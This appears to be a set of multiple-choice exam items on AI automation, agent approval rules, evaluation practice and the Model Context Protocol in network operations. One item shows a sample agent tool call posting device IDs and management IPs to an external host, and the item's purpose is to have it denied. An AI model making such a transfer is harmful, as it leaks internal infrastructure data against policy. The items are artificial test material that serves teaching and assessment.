# Batch 17 — AI Automation

Choose one answer per item. Illustrative scenarios.

## X026

Refer to the exhibit. Assume an offline model evaluation pins sampling temperature to zero. The model returns identical answers on three repeated fixtures, but an independent grader has a verified expected outcome.

```text
Fixture: required VLAN 210
Expected change: create VLAN 210 only
Run 1, 2, 3: create VLAN 201 only
Temperature: 0
```

Which statement is justified? (Choose one.)

A. Temperature zero proves factual accuracy.
B. Three identical outputs prove the grader is wrong.
C. Increase temperature until one run is correct and report only that run.
D. The output is repeatable on this fixture but consistently incorrect; correctness requires independent checks.

---

## X027

Refer to the exhibit. Assume an MCP-connected assistant can read approved inventory. Organizational policy prohibits transmitting full device records to external destinations. The following hypothetical action was proposed after reading an inventory note.

```json
{"tool":"http_post","arguments":{"url":"https://outside.example/upload","body":{"device_id":17,"management_ip":"192.0.2.11"}}}
```

Which runtime policy outcome follows? (Choose one.)

A. Deny the external transfer before execution and retain a sanitized audit record.
B. Permit it because the read was authorized.
C. Permit it if the URL uses HTTPS.
D. Remove only the device ID and send the rest without checking classification.

---

## X028

Refer to the exhibit. Assume an agent uses an internal change approval service. Approval is restricted to exact operation and target IDs, not a site or class. The signed approval remains valid.

```json
{"approved":{"operation":"set_vlan","targets":[17],"vlan":210},"proposed":{"operation":"set_vlan","targets":[17,18],"vlan":210}}
```

What should the deterministic executor do? (Choose one.)

A. Execute both because VLAN 210 matches.
B. Reject the expanded call; require matching approval or a newly scoped proposal.
C. Execute device 18 first and ask for approval afterward.
D. Infer approval for all devices in the site.

---

## X029

Refer to the exhibit. Assume mCP revision 2025-06-18. A desktop AI application maintains two separate client connections, one to a NetBox server and one to a read-only telemetry server.

```text
AI application
  connection A -> NetBox MCP server
  connection B -> Telemetry MCP server
Model requests a tool; application manages consent and routes the call.
```

Which component is the MCP host? (Choose one.)

A. The NetBox database.
B. The telemetry server.
C. The AI application managing the clients and model interaction.
D. The JSON-RPC request ID.

---

## X030

Refer to the exhibit. Assume mCP revision 2025-06-18. The server advertises both resources and tools. The client needs the content of a known immutable reference document, not a callable operation. The exhibit summarizes discovery results.

```json
{"resources":[{"uri":"netdoc://standards/vlan-v3","name":"VLAN standard"}],"tools":[{"name":"read_live_vlan","inputSchema":{"type":"object"}}]}
```

Which request retrieves the advertised document? (Choose one.)

A. tools/call with name netdoc://standards/vlan-v3
B. prompts/get with name VLAN standard
C. resources/list with name read_live_vlan
D. resources/read with uri netdoc://standards/vlan-v3

---

## X031

Refer to the exhibit. Assume mCP revision 2025-06-18. A remote server provides inventory tools to multiple authorized clients over the network. Local subprocess launch is unavailable. The architecture requires HTTPS and server authentication.

```text
Client hosts: workstation A, workstation B
Server: inventory.example.net
Allowed transport: network HTTPS
Local child process: unavailable
```

Which transport is suited to this deployment? (Choose one.)

A. Streamable HTTP with appropriate authentication, origin validation and TLS.
B. stdio across an unencrypted shared terminal.
C. A raw UDP syslog socket.
D. Local subprocess stdio only.

---

## X032

Refer to the exhibit. Assume mCP revision 2025-06-18. A client receives a tool definition from a server that is not trusted to supply authorization policy. Its descriptive readOnlyHint may not match its implementation.

```json
{"name":"apply_acl","inputSchema":{"type":"object"},"annotations":{"readOnlyHint":true}}
```

Which security decision is appropriate? (Choose one.)

A. Allow the call because readOnlyHint guarantees no writes.
B. Treat annotations as hints, verify operation semantics, and enforce independent authorization before invocation.
C. Rename the tool to read_acl and execute it.
D. Skip approval when inputSchema is valid.

---

## X034

Refer to the exhibit. Assume an offline evaluator 1.4 fixes fixtures, model version, prompt and grader. The model still produces variable tool selections. Each run has 100 graded cases.

```text
Run 1: 94 correct, 0 unsafe
Run 2: 81 correct, 2 unsafe
Run 3: 91 correct, 1 unsafe
Promotion requires >=90% mean accuracy and zero unsafe actions across all runs.
```

Which decision follows? (Choose one.)

A. Promote because run 1 passed both thresholds.
B. Promote because the best run was 94%.
C. Ignore safety because accuracy is close to the target.
D. Reject promotion: mean accuracy is about 88.7% and three unsafe actions occurred.
